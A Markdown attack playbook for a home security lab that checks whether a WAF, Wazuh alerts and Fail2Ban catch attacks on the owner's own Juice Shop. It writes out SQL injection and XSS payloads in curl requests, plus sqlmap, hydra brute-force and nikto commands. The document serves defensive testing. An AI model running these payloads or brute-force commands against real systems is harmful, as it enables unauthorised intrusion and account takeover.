# Attack playbook

Run these from the **attacker** (your Windows host, or a terminal) against the WAF at
`http://<ubuntu-vm-ip>/`. Each attack should (1) be **blocked by the WAF**, (2) raise a **Wazuh
alert**, and — if repeated — (3) get the IP **banned by Fail2Ban**.

> ⚠️ Lab only. Target only your own Juice Shop. Replace `<TARGET>` with the WAF IP.

## 0. Baseline (prove normal traffic passes)
```bash
curl -i http://<TARGET>/
# expect: 200 OK, Juice Shop loads. No WAF block, no alert.
```

## 1. SQL injection — expect WAF block (403)
```bash
curl -i "http://<TARGET>/rest/products/search?q=test' OR 1=1--"
# expect: 403 Forbidden from the WAF. Check waf/logs/audit.log + Wazuh alert (rule 100102).
```
With sqlmap (recon-style, harder test):
```bash
sqlmap -u "http://<TARGET>/rest/products/search?q=test" --batch --level=2
```

## 2. XSS — expect WAF block
```bash
curl -i "http://<TARGET>/rest/products/search?q=<script>alert(1)</script>"
# expect: 403. Wazuh rule 100103.
```

## 3. Brute force login — expect Fail2Ban ban
```bash
# hydra (Linux/WSL). Juice Shop login = POST /rest/user/login (JSON).
hydra -l admin@juice-sh.op -P rockyou.txt <TARGET> \
  http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:Invalid"
# after ~5 rapid failures: Fail2Ban bans the source IP. Wazuh rule 100110.
```

## 4. Scanning — expect many WAF blocks + recon alert
```bash
nikto -h http://<TARGET>/
```

## What to capture for the portfolio
- WAF `403` response (terminal + `audit.log` JSON entry)
- Wazuh dashboard: the alert, its severity, the MITRE technique
- `fail2ban-client status modsec-crs` showing the banned IP
- A short before/after: attack blocked, IP banned, alert raised
